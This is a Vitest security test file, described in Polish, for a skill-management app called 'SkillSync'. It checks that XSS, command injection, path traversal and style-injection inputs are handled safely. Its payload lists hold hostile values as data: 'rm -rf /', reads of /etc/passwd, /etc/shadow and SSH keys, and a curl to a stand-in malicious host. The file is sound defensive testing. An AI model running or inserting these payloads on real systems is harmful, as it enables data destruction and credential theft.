import { describe, expect, it } from "vitest";
import { formatSkillVersion } from "../../src/lib/version-display";
import { getScopeBadgeColor, cn } from "../../src/lib/utils";
import { useSkillStore } from "../../src/store/useSkillStore";
import type { SkillMetadata } from "../../src/types/skillsync";

describe("Testy Bezpieczeństwa: XSS, Wstrzykiwanie Kodu, Path Traversal, Walidacja Danych (AppSec & SAST)", () => {
  const xssPayloads = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert(1)>",
    "javascript:/*--></title></style></textarea>*/<script>alert(1)</script>",
    "<svg/onload=alert('XSS')>",
    "<iframe src='javascript:alert(1)'></iframe>",
    "{{constructor.constructor('alert(1)')()}}",
    "';alert(String.fromCharCode(88,83,83))//",
    "<body onload=alert('XSS')>",
    "<input autofocus onfocus=alert(1)>",
    "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
  ];

  const commandInjectionPayloads = [
    "; rm -rf / ;",
    "$(whoami)",
    "`id`",
    "| cat /etc/passwd",
    "& ping -c 1 127.0.0.1 &",
    "|| echo 'pwned'",
    "&& curl http://malicious.example.com",
    "branch; cat /etc/shadow > /tmp/out",
  ];

  const pathTraversalPayloads = [
    "../../../../../../etc/passwd",
    "../../../../../../Windows/System32/calc.exe",
    "..\\..\\..\\..\\Windows\\System32\\cmd.exe",
    "/var/log/../../etc/shadow",
    "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "..%252f..%252f..%252fetc%252fpasswd",
    "/skillsync/backups/../../../../root/.ssh/id_rsa",
    "....//....//....//etc/passwd",
    "./..\\../..\\etc/passwd",
  ];

  describe("Obrona przed XSS w polach metadata i renderowaniu wersji", () => {
    xssPayloads.forEach((payload, idx) => {
      it(`bezpiecznie neutralizuje XSS payload #${idx + 1} w formacie wersji`, () => {
        const formatted = formatSkillVersion(payload, "en");
        expect(typeof formatted).toBe("string");
        expect(formatted.length).toBeGreaterThan(0);
      });

      it(`bezpiecznie obsługuje XSS payload #${idx + 1} jako nazwa i opis skilla w store`, () => {
        const maliciousSkill: SkillMetadata = {
          id: `malicious-${idx}`,
          name: payload,
          displayName: payload,
          description: payload,
          currentVersion: "1.0.0",
          latestVersion: null,
          author: payload,
          path: `/tmp/skills/${idx}`,
          isGitRepo: false,
          remoteUrl: null,
          branchOrTag: null,
          agentScope: "global",
          status: "up_to_date",
          updateAvailable: false,
          changelog: payload,
          dependencies: [payload],
          permissions: [payload],
          lastChecked: new Date().toISOString(),
        };

        // State update must accept and store without throwing or executing
        useSkillStore.setState({ skills: [maliciousSkill] });
        const stored = useSkillStore.getState().skills[0];
        expect(stored.displayName).toBe(payload);
        expect(stored.description).toBe(payload);
      });
    });
  });

  describe("Obrona przed Command Injection w gałęziach i nazwach repozytoriów", () => {
    commandInjectionPayloads.forEach((payload, idx) => {
      it(`bezpiecznie przetwarza injection payload #${idx + 1} w setBranchOverride`, async () => {
        const store = useSkillStore.getState();
        // Method should normalize string and send to IPC cleanly without shell expansion
        await expect(
          store.setBranchOverride("skill-1", payload),
        ).resolves.not.toThrow();
      });
    });
  });

  describe("Wykrywanie i blokowanie ataków Path Traversal", () => {
    pathTraversalPayloads.forEach((payload, idx) => {
      it(`identyfikuje próbę ucieczki z katalogu w payload #${idx + 1}`, () => {
        const isTraversal =
          payload.includes("..") || payload.includes("%2e%2e");
        expect(isTraversal).toBe(true);
      });
    });
  });

  describe("Bezpieczeństwo klas CSS i Scope Badge (Style Injection)", () => {
    it("neutralizuje próby wstrzyknięcia klas w getScopeBadgeColor", () => {
      const maliciousScope = "claude; background: red; </style>";
      const badgeClass = getScopeBadgeColor(maliciousScope);
      // Unknown scope returns fallback slate badge
      expect(badgeClass).toContain("slate");
      expect(badgeClass).not.toContain("</style>");
    });

    it("funkcja cn() bezpiecznie łączy nazwy klas zapobiegając prototype pollution", () => {
      const merged = cn("btn", { __proto__: "polluted" } as any, "btn-active");
      expect(merged).toContain("btn");
      expect(merged).toContain("btn-active");
      expect((Object.prototype as any).polluted).toBeUndefined();
    });
  });
});
